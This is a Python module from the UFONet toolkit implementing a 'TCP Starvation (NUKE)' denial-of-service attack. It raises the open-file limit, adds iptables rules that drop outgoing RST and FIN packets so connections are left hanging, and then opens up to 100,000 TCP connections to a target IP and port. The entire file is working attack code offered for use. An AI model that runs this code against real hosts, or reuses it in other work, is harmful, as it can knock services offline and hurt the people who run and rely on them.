#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core._target import target_host_port
import sys, socket, select, os, time, ipaddress, subprocess
from urllib.parse import urlparse

# UFONet TCP Starvation (NUKE)
def connect(ip, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setblocking(0)
    s.connect_ex((ip, port))
    return s

def _iptables(action, flag, ip, port):
    try:
        subprocess.run(["iptables", action, "OUTPUT", "-d", str(ip), "-p", "tcp", "--dport", str(port), "--tcp-flags", flag, flag, "-j", "DROP"], shell=False, timeout=10)
    except Exception:
        pass

def _valid_ipv4(ip):
    try:
        ipaddress.IPv4Address(ip)
        return True
    except Exception:
        return False

def nukeize(ip, port, rounds):
    if not _valid_ipv4(ip):
        print("[Error] [AI] [NUKE] Target did not resolve to an IPv4 -> [Aborting!]")
        return
    try:
        port = int(port)
    except Exception:
        print("[Error] [AI] [NUKE] Invalid port -> [Aborting!]")
        return
    if not (0 < port <= 65535):
        print("[Error] [AI] [NUKE] Port out of range -> [Aborting!]")
        return
    try:
        rounds = max(1, min(int(rounds), 100000))
    except Exception:
        rounds = 101
    n=0
    rules=False
    epoll = None
    connections = {}
    try: # RFC793 will lacks an exception if reset is not sent
        if sys.platform.startswith("linux"):
            import resource
            try:
                resource.setrlimit(resource.RLIMIT_NOFILE, (100000, 100000)) # modify kernel ulimit to: 100000
            except (ValueError, OSError):
                pass
            _iptables("-A", "RST", ip, port) # modify IPTABLES
            _iptables("-A", "FIN", ip, port)
            rules=True
            epoll = select.epoll()
        for x in range (0, rounds):
            try:
                n=n+1
                s = connect(ip, port)
                print("[Info] [AI] [NUKE] Firing 'nuke' ["+str(n)+"] -> [SHOCKING!]")
                connections[s.fileno()] = s
                if epoll:
                    epoll.register(s.fileno(), select.EPOLLOUT|select.EPOLLONESHOT)
            except Exception:
                print("[Error] [AI] [NUKE] Failed to engage with 'nuke' ["+str(n)+"]")
    except Exception:
        print("[Error] [AI] [NUKE] Failing to engage... -> Is still target online? -> [Checking!]")
    finally:
        for s in list(connections.values()):
            try:
                s.close()
            except Exception:
                pass
        if epoll:
            try:
                epoll.close()
            except Exception:
                pass
        if rules:
            _iptables("-D", "FIN", ip, port) # restore IPTABLES
            _iptables("-D", "RST", ip, port)

class NUKE(object):
    def attacking(self, target, rounds):
        print("[Info] [AI] TCP Starvation (NUKE) is ready to fire: [" , rounds, "nukes ]")
        target, port = target_host_port(target)
        try:
            ip = socket.gethostbyname(target)
        except Exception:
            try:
                import dns.resolver
                r = dns.resolver.Resolver()
                from core._dns_pool import random_resolvers; r.nameservers = random_resolvers(2)
                url = urlparse(target)
                a = r.resolve(url.netloc, "A") # A record
                for rd in a:
                    ip = str(rd)
            except Exception:
                ip = target
        if ip == "127.0.0.1" or ip == "localhost":
            print("[Info] [AI] [NUKE] Sending message '1/0 %====D 2 Ur ;-0' to 'localhost' -> [OK!]\n")
            return
        nukeize(ip, port, rounds) # attack with NUKE using threading
